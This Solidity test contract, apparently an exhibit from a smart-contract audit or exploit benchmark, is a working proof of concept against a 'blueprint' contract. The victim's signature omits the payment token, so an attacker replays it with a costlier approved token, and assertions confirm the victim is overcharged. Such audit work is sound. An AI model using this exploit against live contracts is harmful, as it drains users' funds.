// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L01_r2 is ExhibitHarness {
    MockERC20 private l01CheapToken;
    MockERC20 private l01ExpensiveToken;
    address private l01Victim;
    address private l01Attacker = address(0xBAD);

    bytes32 private constant L01_PROJECT_ID = keccak256("L01-project");
    string private constant L01_BASE64_PROPOSAL = "base64Proposal";
    string private constant L01_SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        l01CheapToken = new MockERC20();
        l01ExpensiveToken = new MockERC20();
        l01Victim = vm.addr(0xA11CE);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _l01Setup();

        _victim(l01Victim);
        _attacker(l01Attacker);
        _protocol(address(blueprint));
        _measureToken(address(l01ExpensiveToken));
        _measureToken(address(l01CheapToken));

        (bytes memory sig,) = _l01Sign();
        uint256 victimBefore = l01ExpensiveToken.balanceOf(l01Victim);
        uint256 feeBefore = l01ExpensiveToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(l01Attacker);
        blueprint.createAgentWithTokenWithSig(
            L01_PROJECT_ID,
            L01_BASE64_PROPOSAL,
            address(0),
            L01_SERVER_URL,
            address(l01ExpensiveToken),
            sig
        );

        assertEq(
            l01ExpensiveToken.balanceOf(l01Victim),
            victimBefore - 1000,
            "victim was not charged the substituted expensive token"
        );
        assertEq(
            l01ExpensiveToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            feeBefore + 1000,
            "fee was not extracted in the substituted token"
        );
        assertEq(l01CheapToken.balanceOf(l01Victim), 100000, "intended cheap token should be untouched");
    }

    function _l01Setup() private {
        blueprint.addPaymentAddress(address(l01CheapToken));
        blueprint.addPaymentAddress(address(l01ExpensiveToken));
        blueprint.setCreateAgentTokenCost(address(l01CheapToken), 100);
        blueprint.setCreateAgentTokenCost(address(l01ExpensiveToken), 1000);

        l01CheapToken.mint(l01Victim, 100000);
        l01ExpensiveToken.mint(l01Victim, 100000);

        vm.startPrank(l01Victim);
        l01CheapToken.approve(address(blueprint), type(uint256).max);
        l01ExpensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _l01Sign() private view returns (bytes memory sig, address signer) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(L01_PROJECT_ID, L01_BASE64_PROPOSAL, L01_SERVER_URL);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
        signer = vm.addr(pk);
    }
}
